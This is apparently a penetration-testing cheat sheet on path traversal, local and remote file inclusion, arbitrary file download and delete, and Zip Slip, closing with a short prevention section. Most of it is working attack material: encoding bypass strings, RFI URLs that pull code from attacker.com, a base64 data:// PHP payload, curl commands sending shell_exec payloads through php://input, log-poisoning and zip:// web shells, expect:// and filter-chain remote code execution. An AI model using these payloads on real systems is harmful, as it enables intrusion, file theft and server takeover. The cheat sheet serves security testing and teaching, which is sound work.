# 💣 Path Traversal (Directory Traversal)

Path Traversal occurs when **unsanitized user input is used to build a file system path**, allowing an attacker to break out of the intended directory and access, read, write, or sometimes execute files outside the application's web root.

This umbrella covers several closely related sub-vulnerabilities, all documented below:

- **Directory Traversal** — navigating outside the intended base folder.
- **File Read, Write & Delete** — reading sensitive files, writing new ones, or deleting existing ones via a traversal point.
- **Remote File Inclusion (RFI)** — PHP (and similar) `include`/`require` pulling a file from a remote URL.
- **Local File Inclusion (LFI)** — PHP (and similar) `include`/`require` pulling a local file the attacker controls or chooses.
- **Arbitrary File Download** — abusing a download endpoint to fetch files outside the intended directory.

## 🧠 1. What is Path Traversal?

Many web applications build file paths using user input via functions like:

- `open()` / `fopen()` (Python/PHP)
- `include()` / `require()` (PHP — becomes **Local/Remote File Inclusion**)
- `File()` / `Paths.get()` (Java)
- `fs.readFile()` / `path.join()` (Node.js)
- `send_file()` / `static` route handlers (web frameworks)

If user input is not properly sanitized, canonicalized, or validated against an allowlist, an attacker can inject `../` sequences (or OS-specific equivalents) to escape the intended base directory.

## 📥 2. Vulnerable Code Example & Mechanics

### Python Example

```python
from flask import Flask, request, send_file

app = Flask(__name__)

@app.route("/download")
def download():
    filename = request.args.get("file")
    # Unsanitized path concatenation
    return send_file("/var/www/uploads/" + filename)
```

If the input provided is: `../../../../etc/passwd`

The resolved path becomes: `/var/www/uploads/../../../../etc/passwd` → `/etc/passwd`

## 🧩 3. Directory Traversal — Basic Probing

Start by probing the base parameter itself to understand how the application resolves the path, before trying to reach a specific sensitive file.

```
?path=data                 --> baseline, confirm the parameter controls a real directory/file
?path=../data              --> one level up, confirm traversal is possible at all
?path=/../data             --> leading slash + traversal (tests absolute-path handling)
?path=\..\data             --> backslash variant (Windows-style resolver, or mixed-OS code)
?path=../data              --> if blocked/flagged → WAF or filter is present, move to evasion (section 6)
?path=/app/data            --> absolute path straight to the real app directory (confirms the base dir)
```

The goal here is **fingerprinting**: does the app strip `../`? Does it care about leading `/`? Does it accept backslashes? Each answer narrows down which payload family (section 6) will work.

## ⚡ 4. Traversal Sequences & Separators

The sequence and separator depend on the operating system and how the path is later normalized.

### Linux / Unix

- `../` : Moves up one directory level.
- `/etc/passwd`, `/proc/self/environ`, `/proc/self/cmdline` : Common high-value absolute targets.
- Null byte `%00` (legacy PHP < 5.3.4, or any code using C-style string length) : Truncates the string at the server/OS level, dropping anything appended after it — e.g., a forced extension.
  - `index%00` → server appends `.txt` internally, but the OS sees just `index` (extension is cut off by the null byte)
  - `index.php%00` → forces the app to treat the request as `index.php`, while a `.txt` suffix the code tries to append never gets applied, so content meant to be served as text (e.g. `txtindex.php`) can be reached/rendered as if it were the raw file

### Windows

- `..\` : Moves up one directory level.
- `..\..\..\windows\win.ini`, `..\..\..\boot.ini` : Common high-value absolute targets.
- Drive letters: `C:\`, UNC paths `\\attacker\share\` : Can sometimes force SMB auth capture.

## 🛡️ 5. Encoding & Bypass Cheatsheet

When `../` or `/` are filtered or a WAF is in front of the app, encode the characters so the filter doesn't recognize them, while the backend's path-resolution layer still decodes and interprets them correctly.

### 5.1 Single URL Encoding

| Char | Encoded |
|---|---|
| `.` | `%2e` |
| `/` | `%2f` |

```
%2e%2e%2f  →  ../
```

### 5.2 Double URL Encoding

Encode the `%` sign itself (`%` → `%25`), so the already-encoded payload gets encoded a second time. Useful when the WAF decodes once before inspecting, but the app/framework decodes twice.

```
%   → %25
.   → %2e → %252e
/   → %2f → %252f

%252e%252e%252f  →  (decodes once to) %2e%2e%2f  →  (decodes twice to) ../
```

Full 3-level traversal, double-encoded:

```
%25%32%65%25%32%65%25%32%66%25%32%65%25%32%65%25%32%66
```

### 5.3 Per-Character Hex Encoding (how the above is actually built)

Breaking down `%252e%252e%252f` character by character — each hex pair is itself percent-encoded:

```
%25 → %      (the percent sign)
%32 → 2
%65 → e
%66 → f

%25%32%65%25%32%65%25%32%66  →  %2e%2e%2f  →  ../
```

This technique is useful when a filter specifically blocks the literal string `%2e` or `%2f` but doesn't re-normalize a fully re-encoded version of those same bytes.

### 5.4 Other Bypass Variants

| Technique | Example | Bypasses |
|---|---|---|
| Non-recursive strip | `....//` | Filters that remove `../` only once, not iteratively |
| Overlong UTF-8 | `%c0%ae%c0%ae%c0%af` | Legacy/unpatched Unicode decoders |
| Backslash mix | `..\/` or `/..\..\` | Normalization logic written only for one OS style |
| Null byte | `%00` | Legacy PHP/C string-handling truncation bugs |
| Path parameter | `..;/` | Old servlet containers splitting on `;` |

## 📍 6. Attack Surface & Discovery (Where to Look)

### Common Parameter Names

- **File reference:** `file`, `filename`, `path`, `page`, `doc`, `document`, `name`, `folder`, `dir`
- **Download / Export:** `download`, `export`, `attachment`, `report`, `resource`, `img`, `image`
- **Template / Include:** `template`, `view`, `lang`, `locale`, `style`, `theme`, `module`, `include`, `page` (classic RFI/LFI parameter name)

### Vulnerable Application Features

- **File Download/Preview Endpoints:** Invoice PDFs, report generators, document viewers, image servers (`?img=user1.png` instead of a static `/images/user.png`).
- **Multi-language Sites:** `?lang=en` loading `lang/en.php` or `locales/en.json`.
- **Theming/Template Engines / Page Routers:** `?page=home` loading `pages/home.php` dynamically — the classic RFI/LFI entry point.
- **Log Viewers / Admin Panels:** Endpoints that read and display server log files.
- **Backup / Export Utilities:** Scripts that shell out to `zip` or `tar` to bundle a directory (e.g. `zip ./bak.zip /home1/user/ -r`, `tar cfv bak.tar /home1/user/*`) and then expose the archive at a predictable or guessable URL (`/zip.php` → `bak2.zip`) — effectively an arbitrary file write/download chain.
- **Archive Extraction (Zip Slip):** Uploading a zip/tar whose entries contain `../` to write files outside the extraction directory.
- **File Upload + Later Inclusion:** Upload endpoints accepting images (`jpg`, `png`, `gif`) or documents (`txt`, `rar`, `zip`) whose content later gets `include()`-d somewhere (LFI via upload, see 7.6).
- **Delete Endpoints:** `del.php?file=...`, cleanup scripts, cache-clearing utilities.

### Discovery Techniques

- **Parameter Fuzzing:** Using `ffuf`, `arjun`, or Burp Intruder to find parameters that accept file-like values.
- **Response Analysis:** Look for file content, size changes, or distinct error messages (e.g., "file not found" vs "permission denied" — reveals whether the path was reached at all).
- **Source/JS Analysis:** Inspect client-side code and API specs (Swagger/OpenAPI) for file-handling endpoints.
- **Known File Extensions:** Try appending `.php`, `.log`, `.conf`, `.ini`, `.yml` to guess readable config/source files.

## 🧪 7. Testing Methodologies (What to Try)

### 7.1 Directory Traversal

See section 3 for the base probing payloads. Once traversal is confirmed, chase depth until you reliably land on `/`:

```
../../../../../etc/passwd
../../../../../../../../../../etc/passwd
../../../../../../../../../../../../../../../etc/passwd
```

Extra `../` beyond the actual root is harmless on Linux (it just stays at `/`), so over-shooting the depth is a safe, common technique to avoid guessing the exact folder depth.

### 7.2 File Read

```
?path=/etc/passwd
?path=index%00              --> null-byte truncation trick (legacy stacks): forces the real file
                                 "index" to be served even though the app appends .txt
?path=index.php%00          --> similarly, bypass a forced .php/.txt suffix to read raw source
```

Classic Linux one-liners for local verification during a manual test (if you have shell access, e.g. SSRF-chained or local testing):

```bash
cat /etc/passwd
cat ../../../../../etc/passwd
cat ../../../../../../../../../../etc/passwd
cat ../../../../../../../../../../../../../../../etc/passwd
```

### 7.3 File Write (via Backup/Archive Scripts)

If the app shells out to build a backup archive, abuse the predictable/guessable output path to turn a write primitive into a download:

```bash
# Server-side (what a vulnerable backup feature does internally)
zip ./bak.zip /home1/snsysftp/ -r
tar cfv bak.tar /home1/snsysftp/*
```

Then simply request the resulting archive directly if it's dropped inside the web root:

```
http://ali.ir/zip.php        --> triggers the backup job
http://ali.ir/bak2.zip       --> download the resulting archive (full directory exfiltration)
```

Also test the equivalent for direct file serving/image params where the "intended" and "actual" resource differ:

```
http://ali.ir/images/user.png     --> intended, static resource
http://ali.ir/?img=user1.png      --> dynamic resource loader — test traversal here instead
```

### 7.4 File Delete

```
del.php?file=ali.jpg                  --> baseline: deletes the intended file
del.php?file=../../../test.php        --> traversal: deletes a file outside the intended directory
```

A file-delete primitive combined with traversal is often more damaging than it looks — it can be used to remove lock files, logs (anti-forensics), or application files to cause denial of service.

### 7.5 Remote File Inclusion (RFI) — PHP

RFI requires the PHP config `allow_url_include = On` (and usually `allow_url_fopen = On`) in `php.ini`. See the official wrapper docs: https://www.php.net/manual/en/wrappers.php

Vulnerable pattern:

```php
$page = $_GET['page'];
include $page . '.php';
```

Because `.php` is appended, terminate the attacker-controlled URL early using `?` or `#` (everything after becomes a query string / fragment on the *remote* request, and PHP simply ignores or mishandles the appended `.php`):

```
http://victim.com/?page=http://attacker.com:9191/1?
http://victim.com/?page=http://attacker.com:9191/1#
```

Where `1` is a file attacker hosts (e.g. `1.php`, but reachable without that extension via the `?`/`#` trick), so the final include call effectively becomes:

```php
include 'http://attacker.com:9191/1' . '.php';   // the .php lands inside the query string / after the #, harmless
```

Filter-bypass variant for naive `http://`/`https://` blacklists (string gets "deduplicated" by a bad filter that strips one occurrence of `http`, leaving a valid URL behind):

```
http://victim.com/?page=hthttptp://attacker.com/3.jpg
```

Using the `data://` wrapper (works when `allow_url_include` is on, doesn't require an external listener):

```
data://text/plain;base64,SSBsb3ZlIFBIUAo=
data://text/plain;base64,PD9waHAgc3lzdGVtKCdscycpOyA/Pg==
```

(The second payload decodes to a PHP one-liner that executes `ls` — confirm RCE this way instead of blind-guessing.)

**`php://input` Wrapper (RCE via POST body)**

When `allow_url_include` is on, the `php://input` wrapper reads the raw POST body as the "included" file content — send the PHP payload directly in the request body instead of hosting it remotely:

```bash
curl -d "<?php echo shell_exec('id'); ?>" "http://target.com:9090/lfi.php?page=php://input"
curl -X POST -d "<?php echo shell_exec('id'); ?>" "http://target.com:2410?page=php://input"
```

**`compress.zlib://` Wrapper**

Fetches and decompresses a remote or local resource through the zlib stream filter — another way to pull in remote content when direct `http://` inclusion is filtered:

```
compress.zlib://http://target.com/r.txt
compress.zlib:///etc/passwd
```

Compare with the plain local read for reference:

```
file:///etc/passwd
```

### 7.6 Local File Inclusion (LFI) — PHP

LFI applies when `allow_url_include = Off`, so only local files can be pulled in — RCE then depends on getting attacker-controlled *content* onto the local disk first (or finding a wrapper that executes inline data).

**1) Log Poisoning**

Inject a PHP payload into a value the server logs, then include the log file through the traversal point:

```
User-Agent: ali123                      --> inject <?php system($_GET['c']); ?> here instead
Referer: alireza123                     --> or here
```

Common log paths to include:

```
/var/log/apache2/access.log
/usr/local/var/log/httpd/access_log
```

```
?page=../../../../var/log/apache2/access.log&c=id
```

**2) File Upload + Inclusion (image polyglots)**

Upload a file with an allowed extension (`jpg`, `png`, `gif`, `txt`, `rar`, `zip`) but embed PHP code inside its metadata/comment field, then include the uploaded file path via traversal:

```bash
# JPEG — embed payload in EXIF metadata
exiftool -imagedescription="<?php phpinfo();die; ?>" 1.jpg

# GIF — embed payload in the comment extension block
gifsicle --comment "<?php phpinfo();die; ?>" 1.gif -o out.gif
```

**3) Wrapper-Based / Direct Path Read**

```
file:///etc/passwd
../../usr/local/var/log/httpd/access_log
file:///usr/local/var/log/httpd/access_log
```

**4) Source Disclosure via `php://filter` (read without executing)**

When you just want the PHP source instead of triggering execution (useful for auditing the include logic itself, or pulling credentials out of a config file):

```
?page=php://filter/convert.base64-encode/resource=index.php
```

Decode the base64 response to get the raw, un-executed source of `index.php`.

**5) `zip://` Wrapper (Upload a Zip, Trigger via Traversal/Include)**

Package the payload inside a zip archive, rename it with an allowed extension (e.g. `.jpg`) to get past upload filters, then reference the internal archive entry with `zip://archive#entry` (URL-encode `#` as `%23`):

```bash
nano payload.php
# <?php system($_GET['cmd']); ?>

zip c.zip payload.php
mv c.zip test.jpg
rm payload.php
```

```
zip://test.jpg#payload.php        --> raw syntax
```

```
http://target.com:9090/index.php?page=zip://test.jpg%23payload.php
```

**6) `expect://` Wrapper (Direct Command Execution)**

If the `expect` PECL module is loaded, this wrapper executes a command directly — no need to smuggle PHP code through a file at all:

```
expect://id
```

**7) LFI → RCE via PHP Filter Chains (no upload needed)**

The classic `php://filter` chain can be abused to *generate* arbitrary PHP code purely through chained filter conversions, turning a plain file-read primitive into RCE without ever writing a file to disk. The [php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator) tool automates building the filter chain for a given payload:

```bash
python3 php_filter_chain_generator.py --chain '<?php system($_GET[c]); ?>'
```

The tool outputs a long `php://filter/...` chain to pass as the `page` parameter value; the backend's `include()` call ends up executing the generated payload.

### 7.7 Arbitrary File Download

Distinguish this from LFI/RFI: there's no `include`/`require` involved, just a download/serving endpoint that trusts user input for the file path.

```
http://ali.ir/images/user.png      --> intended static file
http://ali.ir/?img=user1.png       --> dynamic download param — fuzz this with traversal payloads from sections 3 & 7.2
```

Treat every "download", "export", "attachment" or "report" endpoint the same way as a file-read primitive (section 7.2): the impact is the same (arbitrary file disclosure), only the code path differs.

### 7.8 Zip Slip (Archive Extraction)

Craft an archive where an entry's filename contains `../../../` so that extraction writes outside the target directory (e.g., overwrite a cron job or webshell drop). Tools: `evilarc`, manual zip crafting with modified central directory entries.

### 7.9 Blind Path Traversal

When there's no direct output, confirm via:
- **Timing:** Point the path at a large file (`/dev/urandom` read with a size limit) to observe response delay vs a baseline.
- **OOB:** If the parameter is passed to something that resolves network paths (rare, e.g., UNC paths on Windows `\\attacker-server\share`), listen with `responder` or SMB server for an inbound auth attempt.

## ✅ 8. Confirmation & Classification Matrix (How to Verify)

|Result Type|Description|Verification Criterion|
|---|---|---|
|**Directory Traversal**|Base directory escaped|Different file/dir content returned than the intended base path|
|**File Read (Direct)**|File content returned directly in response body|Recognizable content (e.g., `root:x:0:0:` from `/etc/passwd`, known INI/config structure)|
|**File Read (Blind)**|No content returned, but behavior changes|HTTP status/length delta vs baseline, or timing delta when targeting a large/slow-to-read file|
|**File Write**|Attacker-influenced file created/modified outside intended dir|A harmless marker file (or the backup archive) appears at an unexpected, attacker-reachable path|
|**File Delete**|File outside intended dir removed|Target file confirmed missing/inaccessible after the request (test on a disposable file first)|
|**RFI**|Remote URL successfully included and executed|Command output appears, or a request is logged on the attacker's listener (confirms the include fired)|
|**LFI → RCE**|Local file (log, upload, wrapper) included and interpreted as code|Command output appears in the response, or a confirmed callback/marker is observed|
|**Arbitrary File Download**|Download endpoint returns a file outside the intended directory|Returned content doesn't match the requested filename's "normal" content, or matches a known sensitive file|
|**Zip Slip**|Archive extraction writes outside target dir|File appears at the unexpected path post-extraction (verify via a harmless marker file first)|
|**Out-of-Band**|External interaction triggered (rare, UNC/SMB cases)|Auth attempt or request logged on listener (`responder`, `smbserver.py`, `interactsh`)|

_Note: Always capture a baseline response (normal file request, non-existent file request) to distinguish "path reached but 404" from "path blocked by filter" from "traversal succeeded."_

## ⚒️ 9. Analysis Tools & Payload Repositories

- **Burp Suite:** Intruder with traversal wordlists, response diffing against baseline.
- **ffuf / dotdotpwn:** Automated fuzzing specifically built for path traversal discovery.
- **Zip Slip tooling:** `evilarc` for crafting malicious archives.
- **wfuzz:** Parameter and payload fuzzing with encoding chains.
- **exiftool / gifsicle:** Embedding payloads into image metadata for LFI-via-upload chains.
- **php_filter_chain_generator:** Automates PHP filter-chain generation for LFI → RCE without needing a file upload ([GitHub - synacktiv](https://github.com/synacktiv/php_filter_chain_generator)).
- **Payload Resources:** [PayloadsAllTheThings - Directory Traversal](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Directory%20Traversal), [PHP wrappers reference](https://www.php.net/manual/en/wrappers.php)

## 🛡️ 10. Prevention & Remediation

- ❌ **Avoid Building Paths from User Input:** Never concatenate raw user input into a filesystem path.
- ✅ **Canonicalize & Compare:** Resolve the final path (`realpath()` / `Path.resolve()`) and verify it still starts with the intended base directory, after resolution, not before.
- ✅ **Allowlist File IDs, Not Names:** Map a user-supplied ID/key to an internal path via a lookup table instead of using their input as part of the path.
- ✅ **Strict Input Validation:** Reject input containing `../`, `..\`, null bytes, or absolute path indicators (`/`, `C:\`) before any decoding-dependent logic runs.
- ✅ **Disable Dangerous PHP Settings:** `allow_url_include = Off`, `allow_url_fopen = Off` where not strictly needed, to eliminate RFI entirely.
- ✅ **Never `include()` on User Input:** If dynamic includes are unavoidable, map input to a strict allowlist of filenames, never raw user-controlled strings.
- ✅ **Validate Upload Content, Not Just Extension:** Re-encode/strip metadata from uploaded images server-side to remove embedded payloads (EXIF, comment blocks).
- ✅ **Least Privilege Filesystem Permissions:** Run the application as a low-privileged user with read access scoped only to what's needed.
- ✅ **Chroot / Sandboxing:** Where possible, restrict the process's filesystem view entirely (containers, chroot jails).

